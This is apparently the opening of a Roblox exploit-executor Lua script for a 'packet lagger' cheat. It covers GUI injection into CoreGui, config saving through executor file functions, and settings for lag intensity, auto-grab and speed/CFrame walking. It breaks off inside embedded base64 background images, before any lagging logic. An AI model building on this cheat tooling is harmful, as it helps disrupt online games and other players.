local Players           = game:GetService("Players")
local TweenService      = game:GetService("TweenService")
local UserInputService  = game:GetService("UserInputService")
local RunService        = game:GetService("RunService")
local HttpService       = game:GetService("HttpService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local ContentProvider   = game:GetService("ContentProvider")

local player    = Players.LocalPlayer
local playerGui = player:WaitForChild("PlayerGui")

local guiParent = (gethui and gethui()) or game:GetService("CoreGui")
if not pcall(function() return guiParent.Name end) then guiParent = playerGui end
for _, root in ipairs({ guiParent, playerGui }) do
	local prev = root:FindFirstChild("SPEEXPACLAGER")
	if prev then prev:Destroy() end
end

local FILE = "visible_packet_lagger.json"
local cfg = { Key = "G", Sounds = true, Collapsed = false, CardPos = nil, Intensity = 10000, WalkStuds = 8, WalkDelay = 0.1, UIScale = 0.9, Bg = 1, Version = 1, V1Power = 12000, V1AutoGrab = false, V1CFWalk = false, V1CFStuds = 1, V1CFDelay = 0.1, V2Tab = "PC", V2Custom = 10000, V2Speed = false, V2Studs = 8, V2Interval = 0.1 }
pcall(function()
	if isfile and isfile(FILE) then
		local data = HttpService:JSONDecode(readfile(FILE))
		for k in pairs(cfg) do
			if data[k] ~= nil then cfg[k] = data[k] end
		end
	end
end)
cfg.UIScale = math.clamp(tonumber(cfg.UIScale) or 1, 0.6, 1.4)
cfg.Bg = math.clamp(math.floor(tonumber(cfg.Bg) or 1), 0, 3)
cfg.Version = (tonumber(cfg.Version) == 2) and 2 or 1
cfg.V1Power = math.clamp(math.floor(tonumber(cfg.V1Power) or 12000), 100, 100000)
cfg.V1AutoGrab = cfg.V1AutoGrab == true
cfg.V1CFWalk = cfg.V1CFWalk == true
cfg.V1CFStuds = math.clamp(tonumber(cfg.V1CFStuds) or 1, 0.1, 100)
cfg.V1CFDelay = math.clamp(tonumber(cfg.V1CFDelay) or 0.1, 0.01, 1)
if cfg.V2Tab ~= "PC" and cfg.V2Tab ~= "Mobile" and cfg.V2Tab ~= "Custom" then cfg.V2Tab = "PC" end
cfg.V2Custom = math.clamp(math.floor(tonumber(cfg.V2Custom) or 10000), 1, 100000)
cfg.V2Speed = cfg.V2Speed == true
cfg.V2Studs = math.clamp(tonumber(cfg.V2Studs) or 8, 1, 500)
cfg.V2Interval = math.clamp(tonumber(cfg.V2Interval) or 0.1, 0.01, 5)
local saveToken = 0
local function save()
	saveToken += 1
	local token = saveToken
	task.delay(0.4, function()
		if token ~= saveToken then return end
		pcall(function()
			if writefile then writefile(FILE, HttpService:JSONEncode(cfg)) end
		end)
	end)
end
local function packPos(p) return { p.X.Scale, p.X.Offset, p.Y.Scale, p.Y.Offset } end
local function unpackPos(t, fallback)
	if type(t) == "table" and #t == 4 then return UDim2.new(t[1], t[2], t[3], t[4]) end
	return fallback
end

local C = {
	Bg    = Color3.fromRGB(88, 66, 190),
	Raise = Color3.fromRGB(88, 66, 190),
	Line  = Color3.fromRGB(62, 48, 140),
	Dim   = Color3.fromRGB(130, 120, 165),
	Sub   = Color3.fromRGB(180, 172, 215),
	Text  = Color3.fromRGB(242, 240, 255),
	White = Color3.fromRGB(255, 255, 255),
	On    = Color3.fromRGB(150, 120, 255),
	On2   = Color3.fromRGB(110, 200, 255),
}
local FONT, FONT_B, FONT_K = Enum.Font.Gotham, Enum.Font.GothamMedium, Enum.Font.GothamBold

local function new(class, props, kids)
	local o = Instance.new(class)
	for k, v in pairs(props or {}) do o[k] = v end
	for _, c in ipairs(kids or {}) do c.Parent = o end
	return o
end
local function tween(o, t, props, style, dir)
	local tw = TweenService:Create(o, TweenInfo.new(t, style or Enum.EasingStyle.Quad, dir or Enum.EasingDirection.Out), props)
	tw:Play()
	return tw
end
local function corner(r) return new("UICorner", { CornerRadius = UDim.new(0, r) }) end
local function round() return new("UICorner", { CornerRadius = UDim.new(1, 0) }) end
local function stroke(col, tr, th)
	return new("UIStroke", { Color = col, Transparency = tr or 0, Thickness = th or 1, ApplyStrokeMode = Enum.ApplyStrokeMode.Border })
end
local function label(props)
	props.BackgroundTransparency = 1
	props.Font = props.Font or FONT
	props.TextSize = props.TextSize or 12
	props.TextColor3 = props.TextColor3 or C.Text
	props.TextXAlignment = props.TextXAlignment or Enum.TextXAlignment.Left
	return new("TextLabel", props)
end

local KEYNAMES = {
	LeftShift = "L-Shift", RightShift = "R-Shift", LeftControl = "L-Ctrl", RightControl = "R-Ctrl",
	LeftAlt = "L-Alt", RightAlt = "R-Alt", Return = "Enter", Backspace = "Bksp", Space = "Space",
	CapsLock = "Caps", Tab = "Tab",
	ButtonA = "A", ButtonB = "B", ButtonX = "X", ButtonY = "Y",
	ButtonL1 = "L1", ButtonR1 = "R1", ButtonL2 = "L2", ButtonR2 = "R2",
	ButtonL3 = "L3", ButtonR3 = "R3", ButtonStart = "Start", ButtonSelect = "Select",
	DPadUp = "D-Up", DPadDown = "D-Down", DPadLeft = "D-Left", DPadRight = "D-Right",
}

local gui = new("ScreenGui", {
	Name = "SPEEXPACLAGER", ResetOnSpawn = false, IgnoreGuiInset = true,
	ZIndexBehavior = Enum.ZIndexBehavior.Sibling, DisplayOrder = 100, Parent = guiParent,
})
local function play(name, pitch) return end

local active = false
local hooks = {}
local conns = {}
local function track(sig, fn)
	local c = sig:Connect(fn)
	conns[#conns + 1] = c
	return c
end
local setActive
local contents 
local Event
local lagging, lagThread = false, nil
local startLagging, stopLagging

local touchOnly = UserInputService.TouchEnabled and not UserInputService.KeyboardEnabled
local W = 262
local V1_PH, V2_PH = 236, 284 
local function heightFor(v) return 124 + (v == 2 and V2_PH or V1_PH) + 8 end
local H = heightFor(cfg.Version)
local COLL_H = 96

local BG_DATA = {
	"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